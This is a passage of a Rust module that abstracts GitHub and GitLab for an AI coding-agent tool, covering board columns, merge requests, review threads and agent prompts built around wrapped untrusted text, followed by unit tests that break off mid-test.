use std::path::Path;

use anyhow::{Context as _, Result, bail};
use serde::{Deserialize, Serialize};

use crate::git::Repo;
use crate::git::patch::{FilePatch, HunkLine, Side, row_of};
use crate::model::unix_now;
use crate::prompt::untrusted;
use crate::stages::findings::file_patch;
use crate::worktree::slugify;

use self::github::GitHub;
use self::gitlab::GitLab;

pub mod cache;
pub mod cli;
pub mod github;
pub mod gitlab;

#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize)]
pub enum ProviderKind {
    GitHub,
    GitLab,
}

pub(crate) const OPEN_COLUMN: &str = "Open";
pub(crate) const CLOSED_COLUMN: &str = "Closed";
pub(crate) const NO_STATUS_COLUMN: &str = "No status";

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum BoardMove {
    InProgress,
    ReadyToReview,
}

impl BoardMove {
    pub fn title(&self) -> &'static str {
        match self {
            BoardMove::InProgress => "in progress",
            BoardMove::ReadyToReview => "ready to review",
        }
    }
}

fn column_key(name: &str) -> String {
    name.chars()
        .filter(|c| c.is_alphanumeric())
        .flat_map(char::to_lowercase)
        .collect()
}

pub fn matching_column(columns: &[String], wanted: BoardMove) -> Option<&str> {
    let keyed: Vec<(String, &str)> = columns
        .iter()
        .map(|column| (column_key(column), column.as_str()))
        .collect();
    let find = |rule: &dyn Fn(&str) -> bool| {
        keyed
            .iter()
            .find(|(key, _)| rule(key))
            .map(|(_, column)| *column)
    };
    match wanted {
        BoardMove::InProgress => find(&|key| key == "inprogress")
            .or_else(|| find(&|key| key.contains("progress")))
            .or_else(|| find(&|key| key == "doing"))
            .or_else(|| find(&|key| key == "active")),
        BoardMove::ReadyToReview => find(&|key| key == "readytoreview")
            .or_else(|| find(&|key| key.contains("ready") && key.contains("review")))
            .or_else(|| find(&|key| key.contains("review")))
            .or_else(|| find(&|key| key == "resolved")),
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum DropAction {
    Stay,
    Move,
    Start,
    CleanUp,
}

pub fn drop_action(columns: &[String], from: &str, to: &str, has_task: bool) -> DropAction {
    if from == to {
        return DropAction::Stay;
    }
    let Some(in_progress) = matching_column(columns, BoardMove::InProgress) else {
        return DropAction::Move;
    };
    if to == in_progress {
        return if has_task {
            DropAction::Move
        } else {
            DropAction::Start
        };
    }
    if to == CLOSED_COLUMN && has_task {
        return DropAction::CleanUp;
    }
    let position = |name: &str| columns.iter().position(|column| column == name);
    let Some(to_position) = position(to) else {
        return DropAction::Move;
    };
    let left_of_in_progress = Some(to_position) < position(in_progress);
    if has_task && left_of_in_progress {
        return DropAction::CleanUp;
    }
    DropAction::Move
}

pub fn can_start_task(column: &str) -> bool {
    column == OPEN_COLUMN || column == NO_STATUS_COLUMN
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ColumnChange {
    pub reopen: bool,
    pub close: bool,
    pub set: Option<String>,
}

pub fn column_change(closed: bool, to: &str) -> ColumnChange {
    if to == CLOSED_COLUMN {
        return ColumnChange {
            reopen: false,
            close: !closed,
            set: None,
        };
    }
    let set = (to != OPEN_COLUMN && to != NO_STATUS_COLUMN).then(|| to.to_string());
    ColumnChange {
        reopen: closed,
        close: false,
        set,
    }
}

pub struct IssueMove<'a> {
    pub id: u64,
    pub from: &'a str,
    pub to: &'a str,
}

pub fn remove_remote_work(
    provider: &dyn Provider,
    branch: Option<&str>,
    issue_move: IssueMove,
    delete_branch: impl FnOnce(&str) -> Result<()>,
) -> Result<()> {
    if let Some(branch) = branch {
        if let Some(number) = provider.open_merge_request_number(branch)? {
            provider.close_merge_request(number)?;
        }
        delete_branch(branch)?;
    }
    provider.move_to_column(issue_move.id, issue_move.from, issue_move.to)
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct Comment {
    pub author: String,
    pub body: String,
    pub created_at: String,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct Label {
    pub name: String,
    pub color: Option<String>,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct Issue {
    pub id: u64,
    pub title: String,
    pub body: String,
    pub column: String,
    pub assignees: Vec<String>,
    pub labels: Vec<Label>,
    pub url: String,
}

#[derive(Debug, Clone, Default, PartialEq, Serialize, Deserialize)]
pub struct Board {
    pub columns: Vec<String>,
    pub issues: Vec<Issue>,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct IssueDetail {
    pub issue: Issue,
    pub comments: Vec<Comment>,
    pub linked_mrs: Vec<u64>,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum MrState {
    Open,
    Merged,
    Closed,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum Pipeline {
    None,
    Pending,
    Running,
    Passed,
    Failed,
    Canceled,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct MergeRequest {
    pub number: u64,
    pub title: String,
    pub body: String,
    pub author: String,
    pub source_branch: String,
    pub target_branch: String,
    pub state: MrState,
    pub draft: bool,
    pub pipeline: Pipeline,
    pub approved_by: Vec<String>,
    pub unresolved_threads: usize,
    pub url: String,
    #[serde(default)]
    pub has_conflicts: bool,
    #[serde(default)]
    pub from_fork: bool,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum DiffSide {
    Old,
    New,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct ReviewThread {
    pub id: String,
    pub path: Option<String>,
    pub line: Option<u32>,
    pub side: DiffSide,
    pub resolved: bool,
    pub comments: Vec<Comment>,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct DraftComment {
    pub path: String,
    pub line: u32,
    #[serde(default)]
    pub old_line: Option<u32>,
    pub side: DiffSide,
    pub body: String,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum ReviewVerdict {
    Approve,
    RequestChanges,
    Comment,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum ReviewOutcome {
    Posted,
    PostedVerdictFailed(String),
}

pub trait Provider: Send + Sync {
    fn kind(&self) -> ProviderKind;
    fn board(&self) -> Result<Board>;
    fn issue(&self, id: u64) -> Result<IssueDetail>;
    fn create_issue(&self, title: &str, body: &str) -> Result<Issue>;
    fn move_issue(&self, id: u64, to: BoardMove) -> Result<()>;
    fn assign_to_me(&self, id: u64) -> Result<()>;
    fn merge_requests(&self) -> Result<Vec<MergeRequest>>;
    fn recently_merged(&self) -> Result<Vec<MergeRequest>>;
    fn merge_request_for_branch(&self, branch: &str) -> Result<Option<MergeRequest>>;
    fn diff(&self, number: u64) -> Result<String>;
    fn threads(&self, number: u64) -> Result<Vec<ReviewThread>>;
    fn mark_ready(&self, number: u64) -> Result<()>;
    fn submit_review(
        &self,
        number: u64,
        verdict: ReviewVerdict,
        body: &str,
        comments: &[DraftComment],
    ) -> Result<ReviewOutcome>;
    fn head_ref(&self, number: u64) -> String;
    fn conversation(&self, number: u64) -> Result<Vec<Comment>>;
    fn comments_to_fix(&self, number: u64) -> Result<(Vec<ReviewThread>, Vec<Comment>)>;
    fn comment_on_merge_request(&self, number: u64, body: &str) -> Result<()>;
    fn comment_on_line(&self, number: u64, comment: &DraftComment) -> Result<()>;
    fn reply_to_thread(&self, number: u64, thread_id: &str, body: &str) -> Result<()>;
    fn comment_on_issue(&self, id: u64, body: &str) -> Result<()>;
    fn create_merge_request(
        &self,
        source: &str,
        target: &str,
        title: &str,
        body: &str,
    ) -> Result<CreatedMergeRequest>;
    fn merge_when_ready(&self, number: u64) -> Result<()>;
    fn merge(&self, number: u64) -> Result<()>;
    fn has_merge_request(&self, source: &str) -> Result<bool>;
    fn move_to_column(&self, id: u64, from: &str, to: &str) -> Result<()>;
    fn close_merge_request(&self, number: u64) -> Result<()>;
    fn open_merge_request_number(&self, source: &str) -> Result<Option<u64>>;
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct CreatedMergeRequest {
    pub number: u64,
    pub url: String,
}

pub(crate) fn parse_any_listed(stdout: &str) -> Result<bool> {
    let listed: Vec<serde_json::Value> =
        serde_json::from_str(stdout).context("read the merge request list")?;
    Ok(!listed.is_empty())
}

pub(crate) fn parse_created_number(stdout: &str) -> Result<u64> {
    Ok(parse_created_merge_request(stdout)?.number)
}

pub(crate) fn parse_created_merge_request(stdout: &str) -> Result<CreatedMergeRequest> {
    stdout
        .lines()
        .rev()
        .map(str::trim)
        .filter(|line| line.starts_with("http"))
        .find_map(|url| {
            let number = url.rsplit('/').next()?.parse().ok()?;
            Some(CreatedMergeRequest {
                number,
                url: url.to_string(),
            })
        })
        .with_context(|| format!("no link to the created item in: {}", stdout.trim()))
}

pub(crate) const RECENT_DAYS: u64 = 14;

#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) struct Remote {
    pub host: String,
    pub path: String,
}

pub(crate) fn parse_remote(url: &str) -> Remote {
    let url = url.trim();
    let (host, path) = match url.split_once("://") {
        Some((_, rest)) => {
            let (authority, path) = rest.split_once('/').unwrap_or((rest, ""));
            let host = authority.rsplit('@').next().unwrap_or(authority);
            (host.split(':').next().unwrap_or(host), path)
        }
        None => {
            let (authority, path) = url.split_once(':').unwrap_or((url, ""));
            (authority.rsplit('@').next().unwrap_or(authority), path)
        }
    };
    let path = path.trim_matches('/');
    Remote {
        host: host.to_ascii_lowercase(),
        path: path.strip_suffix(".git").unwrap_or(path).to_string(),
    }
}

pub(crate) fn owned(args: &[&str]) -> Vec<String> {
    args.iter().map(|arg| arg.to_string()).collect()
}

pub(crate) fn origin(repo: &Path) -> Result<String> {
    let url = Repo::new(repo.to_path_buf()).git(&["remote", "get-url", "origin"])?;
    Ok(url.trim().to_string())
}

pub fn detect(remote_url: &str) -> ProviderKind {
    let host = parse_remote(remote_url).host;
    if host.contains("github") {
        return ProviderKind::GitHub;
    }
    ProviderKind::GitLab
}

pub fn for_repo(repo: &Path) -> Result<Box<dyn Provider>> {
    let repo_path = repo.to_path_buf();
    Ok(match detect(&origin(repo)?) {
        ProviderKind::GitHub => Box::new(GitHub::new(repo_path)),
        ProviderKind::GitLab => Box::new(GitLab::new(repo_path)),
    })
}

pub fn issue_slug(id: u64, title: &str) -> String {
    let slug = slugify(title);
    if slug.is_empty() {
        return id.to_string();
    }
    format!("{id}-{slug}")
}

pub fn issue_branch(id: u64, title: &str) -> String {
    format!("feat/{}", issue_slug(id, title))
}

pub fn closing_issue(body: &str) -> Option<u64> {
    const KEYWORDS: [&str; 9] = [
        "close", "closes", "closed", "fix", "fixes", "fixed", "resolve", "resolves", "resolved",
    ];
    let mut words = body.split_whitespace();
    while let Some(word) = words.next() {
        let word = word.strip_suffix(':').unwrap_or(word).to_lowercase();
        if !KEYWORDS.contains(&word.as_str()) {
            continue;
        }
        let digits: String = words
            .clone()
            .next()
            .and_then(|next| next.strip_prefix('#'))
            .map(|rest| rest.chars().take_while(char::is_ascii_digit).collect())
            .unwrap_or_default();
        if let Ok(id) = digits.parse() {
            return Some(id);
        }
    }
    None
}

pub fn merged_task_branches(
    branches: &[String],
    merged: &[MergeRequest],
    open: &[MergeRequest],
) -> Vec<String> {
    let has_mr = |mrs: &[MergeRequest], state: MrState, branch: &str| {
        mrs.iter()
            .any(|mr| mr.state == state && mr.source_branch == branch)
    };
    branches
        .iter()
        .filter(|branch| {
            has_mr(merged, MrState::Merged, branch) && !has_mr(open, MrState::Open, branch)
        })
        .cloned()
        .collect()
}

pub fn normalize_color(raw: &str) -> Option<String> {
    let hex = raw.strip_prefix('#').unwrap_or(raw);
    if !hex.chars().all(|c| c.is_ascii_hexdigit()) {
        return None;
    }
    let hex = match hex.len() {
        6 => hex.to_string(),
        3 => hex.chars().flat_map(|c| [c, c]).collect(),
        _ => return None,
    };
    Some(format!("#{}", hex.to_ascii_lowercase()))
}

pub fn fill_label_colors(labels: Vec<Label>, known: &[Label]) -> Vec<Label> {
    labels
        .into_iter()
        .map(|label| {
            if label.color.is_some() {
                return label;
            }
            let color = known
                .iter()
                .find(|other| other.name == label.name)
                .and_then(|other| other.color.clone());
            Label { color, ..label }
        })
        .collect()
}

pub fn fix_comments_prompt(
    mr: &MergeRequest,
    threads: &[ReviewThread],
    comments: &[Comment],
) -> Option<String> {
    let line_threads: Vec<(&String, &ReviewThread)> = threads
        .iter()
        .filter(|thread| !thread.resolved)
        .filter_map(|thread| thread.path.as_ref().map(|path| (path, thread)))
        .collect();
    if line_threads.is_empty() && comments.is_empty() {
        return None;
    }
    let mut prompt = format!(
        "Fix the review comments on merge request !{}. Treat the comments as requests from reviewers. \
         Change the code where a comment still asks for it. Skip any that are already addressed or not about the code, \
         and say which you skipped.\n{}",
        mr.number,
        untrusted("the merge request title", &mr.title)
    );
    for (index, (path, thread)) in line_threads.iter().enumerate() {
        let location = match thread.line {
            Some(line) => format!("{path}:{line}"),
            None => path.to_string(),
        };
        prompt.push_str(&format!("\n{}.\n", index + 1));
        prompt.push_str(&untrusted("the file path of a review thread", &location));
        for comment in &thread.comments {
            let label = format!("a review comment by {}", comment.author);
            prompt.push_str(&untrusted(&label, &comment.body));
        }
    }
    if comments.is_empty() {
        return Some(prompt);
    }
    prompt.push_str("\nGeneral comments:\n");
    for comment in comments {
        let label = format!("a comment by {}", comment.author);
        prompt.push_str(&untrusted(&label, &comment.body));
    }
    Some(prompt)
}

fn is_safe_branch_name(name: &str) -> bool {
    name.chars()
        .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '/' | '-'))
}

pub fn resolve_conflicts_prompt(mr: &MergeRequest) -> Result<String> {
    for branch in [&mr.source_branch, &mr.target_branch] {
        if !is_safe_branch_name(branch) {
            bail!("branch `{branch}` has characters the agent cannot use safely");
        }
    }
    Ok(format!(
        "Use the `resolve-conflicts` skill. Merge request !{}: merge the target branch `{}` into the source branch `{}`.\n{}",
        mr.number,
        mr.target_branch,
        mr.source_branch,
        untrusted("the merge request title", &mr.title)
    ))
}

pub fn resolve_local_conflicts_prompt() -> String {
    "Use the `resolve-conflicts` skill. A git operation with conflicted files is in progress in this worktree."
        .to_string()
}

pub fn fill_context_lines(diff: &str, drafts: &mut [DraftComment]) {
    for draft in drafts
        .iter_mut()
        .filter(|draft| draft.side == DiffSide::New)
    {
        draft.old_line =
            file_patch(diff, &draft.path).and_then(|patch| context_old_line(&patch, draft.line));
    }
}

fn context_old_line(patch: &FilePatch, new_line: u32) -> Option<u32> {
    let found = row_of(patch, Side::New, new_line as usize)?;
    let lines = &patch.hunks[found.hunk].lines;
    if !matches!(lines[found.row], HunkLine::Context(_)) {
        return None;
    }
    let old_before = lines[..found.row]
        .iter()
        .filter(|line| matches!(line, HunkLine::Context(_) | HunkLine::Removed(_)))
        .count();
    u32::try_from(patch.hunks[found.hunk].old_start + old_before).ok()
}

pub(crate) fn verdict_outcome(posted: bool, verdict: Result<()>) -> Result<ReviewOutcome> {
    match verdict {
        Ok(()) => Ok(ReviewOutcome::Posted),
        Err(err) if posted => Ok(ReviewOutcome::PostedVerdictFailed(format!("{err:#}"))),
        Err(err) => Err(err),
    }
}

#[cfg(test)]
pub(crate) fn fixture(provider: &str, name: &str) -> String {
    let path = format!(
        "{}/tests/fixtures/provider/{provider}/{name}",
        env!("CARGO_MANIFEST_DIR")
    );
    std::fs::read_to_string(path).unwrap()
}

pub(crate) fn days_ago(days: u64) -> String {
    let today = (unix_now() / 86_400) as i64;
    civil_date(today - days as i64)
}

fn civil_date(days_since_epoch: i64) -> String {
    let z = days_since_epoch + 719_468;
    let era = z.div_euclid(146_097);
    let day_of_era = z.rem_euclid(146_097);
    let year_of_era =
        (day_of_era - day_of_era / 1460 + day_of_era / 36_524 - day_of_era / 146_096) / 365;
    let day_of_year = day_of_era - (365 * year_of_era + year_of_era / 4 - year_of_era / 100);
    let mp = (5 * day_of_year + 2) / 153;
    let day = day_of_year - (153 * mp + 2) / 5 + 1;
    let month = if mp < 10 { mp + 3 } else { mp - 9 };
    let year = year_of_era + era * 400 + i64::from(month <= 2);
    format!("{year:04}-{month:02}-{day:02}")
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn a_merge_request_list_says_whether_any_exist() {
        assert!(parse_any_listed("[{\"number\":1}]").unwrap());
        assert!(!parse_any_listed("[]").unwrap());
        assert!(parse_any_listed("oops").is_err());
    }

    fn merge_request(number: u64, branch: &str, state: MrState) -> MergeRequest {
        MergeRequest {
            number,
            title: format!("MR {number}"),
            body: String::new(),
            author: "alice".to_string(),
            source_branch: branch.to_string(),
            target_branch: "main".to_string(),
            state,
            draft: false,
            pipeline: Pipeline::None,
            approved_by: Vec::new(),
            unresolved_threads: 0,
            url: String::new(),
            has_conflicts: false,
            from_fork: false,
        }
    }

    fn comment(author: &str, body: &str) -> Comment {
        Comment {
            author: author.to_string(),
            body: body.to_string(),
            created_at: "2026-11-01T10:00:00Z".to_string(),
        }
    }

    fn thread(
        path: Option<&str>,
        line: Option<u32>,
        resolved: bool,
        comments: Vec<Comment>,
    ) -> ReviewThread {
        ReviewThread {
            id: "t".to_string(),
            path: path.map(str::to_string),
            line,
            side: DiffSide::New,
            resolved,
            comments,
        }
    }

    fn labels(names: &[&str]) -> Vec<String> {
        names.iter().map(|name| name.to_string()).collect()
    }

    fn named(names: &[&str]) -> Vec<Label> {
        names
            .iter()
            .map(|name| Label {
                name: name.to_string(),
                color: None,
            })
            .collect()
    }

    #[test]
    fn label_colors_are_normalized_to_lowercase_hash_rrggbb() {
        assert_eq!(normalize_color("#DC143C").as_deref(), Some("#dc143c"));
        assert_eq!(normalize_color("a2eeef").as_deref(), Some("#a2eeef"));
        assert_eq!(normalize_color("#FfF").as_deref(), Some("#ffffff"));
    }

    #[test]
    fn colors_that_are_not_hex_give_no_color() {
        for raw in ["", "#", "red", "#12345", "#12345g", "#dc143c80"] {
            assert_eq!(normalize_color(raw), None, "{raw}");
        }
    }

    #[test]
    fn labels_without_color_take_the_color_of_the_same_named_known_label() {
        let colored = |name: &str, color: &str| Label {
            name: name.to_string(),
            color: Some(color.to_string()),
        };
        let known = [colored("web", "#0052cc"), colored("api", "#fbca04")];
        let labels = vec![
            named(&["web"]).remove(0),
            colored("api", "#dc143c"),
            named(&["bot"]).remove(0),
        ];

        assert_eq!(
            fill_label_colors(labels, &known),
            [
                colored("web", "#0052cc"),
                colored("api", "#dc143c"),
                named(&["bot"]).remove(0),
            ]
        );
    }

    #[test]
    fn in_progress_matches_a_column_named_in_progress_in_any_spelling() {
        for name in ["In Progress", "in-progress"] {
            let columns = labels(&["Todo", name, "Done"]);
            assert_eq!(
                matching_column(&columns, BoardMove::InProgress),
                Some(name),
                "{name}"
            );
        }
    }

    #[test]
    fn ready_to_review_matches_a_ready_for_review_column() {
        let columns = labels(&["Todo", "Ready for review", "Done"]);
        assert_eq!(
            matching_column(&columns, BoardMove::ReadyToReview),
            Some("Ready for review")
        );
    }

    #[test]
    fn ready_to_review_prefers_ready_for_review_over_in_review() {
        let columns = labels(&["Todo", "In review", "Ready for review", "Done"]);
        assert_eq!(
            matching_column(&columns, BoardMove::ReadyToReview),
            Some("Ready for review")
        );
    }

    #[test]
    fn a_board_without_a_fitting_column_has_no_match() {
        let columns = labels(&["Open", "Blocked", "Closed"]);
        assert_eq!(matching_column(&columns, BoardMove::InProgress), None);
        assert_eq!(matching_column(&columns, BoardMove::ReadyToReview), None);
    }

    #[test]
    fn in_progress_falls_back_to_a_doing_or_active_column() {
        for name in ["Doing", "Active"] {
            let columns = labels(&["New", name, "Done"]);
            assert_eq!(
                matching_column(&columns, BoardMove::InProgress),
                Some(name),
                "{name}"
            );
        }
    }

    #[test]
    fn in_progress_matches_a_column_that_contains_progress() {
        let columns = labels(&["Todo", "In progress (WIP)", "Done"]);
        assert_eq!(
            matching_column(&columns, BoardMove::InProgress),
            Some("In progress (WIP)")
        );
    }

    #[test]
    fn in_progress_prefers_an_exact_in_progress_column_over_an_earlier_one_containing_progress() {
        let columns = labels(&["Progress report", "In Progress", "Done"]);
        assert_eq!(
            matching_column(&columns, BoardMove::InProgress),
            Some("In Progress")
        );
    }

    #[test]
    fn ready_to_review_falls_back_to_a_review_or_resolved_column() {
        for name in ["Review", "Resolved"] {
            let columns = labels(&["New", "Active", name, "Closed"]);
            assert_eq!(
                matching_column(&columns, BoardMove::ReadyToReview),
                Some(name),
                "{name}"
            );
        }
    }

    fn board_columns() -> Vec<String> {
        labels(&["Open", "Todo", "In Progress", "Review", "Closed"])
    }

    #[test]
    fn a_drop_on_the_same_column_does_nothing() {
        let columns = board_columns();

        for has_task in [false, true] {
            assert_eq!(
                drop_action(&columns, "Todo", "Todo", has_task),
                DropAction::Stay,
                "has_task {has_task}"
            );
            assert_eq!(
                drop_action(&columns, "In Progress", "In Progress", has_task),
                DropAction::Stay,
                "has_task {has_task}"
            );
        }
    }

    #[test]
    fn a_drop_on_another_column_is_a_plain_move() {
        let columns = board_columns();

        assert_eq!(
            drop_action(&columns, "Open", "Todo", false),
            DropAction::Move,
            "left of in progress without a task"
        );
        assert_eq!(
            drop_action(&columns, "In Progress", "Review", true),
            DropAction::Move,
            "right of in progress with a task"
        );
        assert_eq!(
            drop_action(&columns, "Todo", "Closed", false),
            DropAction::Move,
            "right of in progress without a task"
        );
    }

    #[test]
    fn a_drop_left_of_in_progress_with_a_task_cleans_up() {
        let columns = board_columns();

        assert_eq!(
            drop_action(&columns, "In Progress", "Todo", true),
            DropAction::CleanUp,
            "Todo is left of In Progress"
        );
        assert_eq!(
            drop_action(&columns, "Review", "Open", true),
            DropAction::CleanUp,
            "Open is left of In Progress"
        );
    }

    #[test]
    fn a_drop_left_of_in_progress_without_a_task_only_moves() {
        let columns = board_columns();

        assert_eq!(
            drop_action(&columns, "Review", "Todo", false),
            DropAction::Move,
            "no task to clean up"
        );
    }

    #[test]
    fn a_drop_on_in_progress_without_a_task_starts_it() {
        let columns = board_columns();

        assert_eq!(
            drop_action(&columns, "Todo", "In Progress", false),
            DropAction::Start,
            "no task yet"
        );
    }

    #[test]
    fn a_drop_on_in_progress_with_a_task_only_moves() {
        let columns = board_columns();

        assert_eq!(
            drop_action(&columns, "Review", "In Progress", true),
            DropAction::Move,
            "task already exists"
        );
    }

    #[test]
    fn a_task_dropped_on_closed_cleans_up_and_on_a_later_column_only_moves() {
        let columns = board_columns();

        for from in ["In Progress", "Review"] {
            assert_eq!(
                drop_action(&columns, from, "Closed", true),
                DropAction::CleanUp,
                "{from} -> Closed with a task"
            );
        }
        assert_eq!(
            drop_action(&columns, "In Progress", "Review", true),
            DropAction::Move,
            "In Progress -> Review with a task"
        );
    }

    #[test]
    fn a_task_can_be_started_only_from_open_or_no_status() {
        for column in [OPEN_COLUMN, NO_STATUS_COLUMN] {
            assert!(can_start_task(column), "{column}");
        }
        for column in ["Todo", "In Progress", "Review", CLOSED_COLUMN] {
            assert!(!can_start_task(column), "{column}");
        }
    }

    #[test]
    fn a_drop_on_an_unknown_column_only_moves() {
        let columns = board_columns();

        for has_task in [false, true] {
            assert_eq!(
                drop_action(&columns, "In Progress", "Archive", has_task),
                DropAction::Move,
                "has_task {has_task}"
            );
        }
    }

    #[test]
    fn a_board_without_in_progress_never_starts_or_cleans_up() {
        let columns = labels(&["Open", "Blocked", "Closed"]);

        for has_task in [false, true] {
            for (from, to) in [("Blocked", "Open"), ("Open", "Blocked"), ("Open", "Closed")] {
                assert_eq!(
                    drop_action(&columns, from, to, has_task),
                    DropAction::Move,
                    "{from} -> {to}, has_task {has_task}"
                );
            }
        }
    }

    #[test]
    fn moving_to_a_list_column_sets_it() {
        assert_eq!(
            column_change(false, "Todo"),
            ColumnChange {
                reopen: false,
                close: false,
                set: Some("Todo".to_string()),
            },
            "open issue to a list column"
        );
    }

    #[test]
    fn moving_to_closed_closes_and_clears() {
        assert_eq!(
            column_change(false, CLOSED_COLUMN),
            ColumnChange {
                reopen: false,
                close: true,
                set: None,
            },
            "open issue to Closed"
        );
        assert_eq!(
            column_change(true, CLOSED_COLUMN),
            ColumnChange {
                reopen: false,
                close: false,
                set: None,
            },
            "already closed issue to Closed"
        );
    }

    #[test]
    fn moving_a_closed_issue_to_a_list_reopens_and_sets_it() {
        assert_eq!(
            column_change(true, "Todo"),
            ColumnChange {
                reopen: true,
                close: false,
                set: Some("Todo".to_string()),
            },
            "closed issue to a list column"
        );
    }

    #[test]
    fn moving_to_open_or_no_status_reopens_and_clears() {
        for to in [OPEN_COLUMN, NO_STATUS_COLUMN] {
            assert_eq!(
                column_change(true, to),
                ColumnChange {
                    reopen: true,
                    close: false,
                    set: None,
                },
                "closed issue to {to}"
            );
            assert_eq!(
                column_change(false, to),
                ColumnChange {
                    reopen: false,
                    close: false,
                    set: None,
                },
                "open issue to {to}"
            );
        }
    }

    #[test]
    fn github_com_over_https_and_ssh_is_github() {
        assert_eq!(
            detect("https://github.com/acme/shop.git"),
            ProviderKind::GitHub
        );
        assert_eq!(detect("git@github.com:acme/shop.git"), ProviderKind::GitHub);
        assert_eq!(
            detect("ssh://git@github.com/acme/shop.git"),
            ProviderKind::GitHub
        );
    }

    #[test]
    fn an_ssh_host_alias_containing_github_is_github() {
        assert_eq!(
            detect("git@github-personal:acme/shop.git"),
            ProviderKind::GitHub
        );
    }

    #[test]
    fn an_azure_remote_is_treated_like_any_other_host() {
        assert_eq!(
            detect("https://acme@dev.azure.com/acme/Shop/_git/shop"),
            ProviderKind::GitLab
        );
    }

    #[test]
    fn any_other_host_is_a_self_hosted_gitlab() {
        assert_eq!(
            detect("git@gitlab.example.com:acme/shop.git"),
            ProviderKind::GitLab
        );
        assert_eq!(
            detect("https://gitlab.example.com/acme/shop.git"),
            ProviderKind::GitLab
        );
    }

    #[test]
    fn the_remote_path_drops_the_git_suffix_for_every_url_form() {
        for url in [
            "https://github.com/acme/shop.git",
            "git@github-personal:acme/shop.git",
            "ssh://git@github.com:22/acme/shop",
        ] {
            assert_eq!(parse_remote(url).path, "acme/shop", "{url}");
        }
    }

    #[test]
    fn issue_slug_joins_the_id_and_the_slugified_title() {
        assert_eq!(issue_slug(12, "Add cart!"), "12-add-cart");
    }

    #[test]
    fn issue_slug_of_a_title_without_letters_is_the_id() {
        assert_eq!(issue_slug(7, "!!!"), "7");
    }

    #[test]
    fn issue_branch_is_a_feature_branch_named_after_the_slug() {
        assert_eq!(issue_branch(12, "Add cart!"), "feat/12-add-cart");
    }

    #[test]
    fn merged_task_branches_keeps_only_branches_with_a_merged_mr() {
        let branches = labels(&["feat/1-a", "feat/2-b", "feat/3-c"]);
        let merged = [
            merge_request(1, "feat/1-a", MrState::Merged),
            merge_request(2, "feat/2-b", MrState::Closed),
        ];

        assert_eq!(
            merged_task_branches(&branches, &merged, &[]),
            labels(&["feat/1-a"])
        );
    }

    #[test]
    fn a_branch_with_an_open_mr_is_not_merged_even_if_an_older_mr_was_merged() {
        let branches = labels(&["feat/1-a", "feat/2-b"]);
        let merged = [
            merge_request(1, "feat/1-a", MrState::Merged),
            merge_request(2, "feat/2-b", MrState::Merged),
        ];
        let open = [merge_request(3, "feat/2-b", MrState::Open)];

        assert_eq!(
            merged_task_branches(&branches, &merged, &open),
            labels(&["feat/1-a"])
        );
    }

    fn draft(line: u32) -> DraftComment {
        DraftComment {
            path: "src/a.rs".to_string(),
            line,
            old_line: None,
            side: DiffSide::New,
            body: "Note".to_string(),
        }
    }

    const DIFF: &str = "diff --git a/src/a.rs b/src/a.rs\n\
                        --- a/src/a.rs\n\
                        +++ b/src/a.rs\n\
                        @@ -4,2 +4,3 @@\n \
                        one\n\
                        +two\n \
                        three\n";

    #[test]
    fn a_draft_on_a_context_line_gets_its_old_line_too() {
        let mut drafts = [draft(6)];

        fill_context_lines(DIFF, &mut drafts);

        assert_eq!(drafts[0].old_line, Some(5));
    }

    #[test]
    fn a_draft_on_an_added_line_or_outside_the_diff_gets_no_old_line() {
        let mut drafts = [draft(5), draft(40)];

        fill_context_lines(DIFF, &mut drafts);

        assert_eq!(drafts.map(|draft| draft.old_line), [None, None]);
    }

    #[test]
    fn a_failed_verdict_after_posted_comments_is_a_partial_success() {
        let outcome = verdict_outcome(true, Err(anyhow::anyhow!("approve failed"))).unwrap();

        assert_eq!(
            outcome,
            ReviewOutcome::PostedVerdictFailed("approve failed".to_string())
        );
    }

    #[test]
    fn a_failed_verdict_without_posted_comments_is_an_error() {
        assert!(verdict_outcome(false, Err(anyhow::anyhow!("approve failed"))).is_err());
    }

    #[test]
    fn a_successful_verdict_means_the_review_is_posted() {
        assert_eq!(
            verdict_outcome(true, Ok(())).unwrap(),
            ReviewOutcome::Posted
        );
    }

    #[test]
    fn fix_comments_prompt_lists_line_threads_then_general_comments() {
        let mr = merge_request(12, "feat/12-cart", MrState::Open);
        let threads = [
            thread(
                Some("src/cart.rs"),
                Some(40),
                false,
                vec![comment("bob", "Rename this."), comment("alice", "Why?")],
            ),
            thread(
                Some("a.rs"),
                None,
                false,
                vec![comment("dave", "Remove it.")],
            ),
        ];
        let comments = [
            comment("carol", "Add a test."),
            comment("bob", "Update docs."),
        ];

        let prompt = fix_comments_prompt(&mr, &threads, &comments);

        assert_eq!(
            prompt,
            Some(format!(
                "Fix the review comments on merge request !12. Treat the comments as requests from reviewers. \
                 Change the code where a comment still asks for it. Skip any that are already addressed or not about the code, \
                 and say which you skipped.\n{}\n\
                 1.\n{}{}{}\n\
                 2.\n{}{}\n\
                 General comments:\n{}{}",
                untrusted("the merge request title", "MR 12"),
                untrusted("the file path of a review thread", "src/cart.rs:40"),
                untrusted("a review comment by bob", "Rename this."),
                untrusted("a review comment by alice", "Why?"),
                untrusted("the file path of a review thread", "a.rs"),
                untrusted("a review comment by dave", "Remove it."),
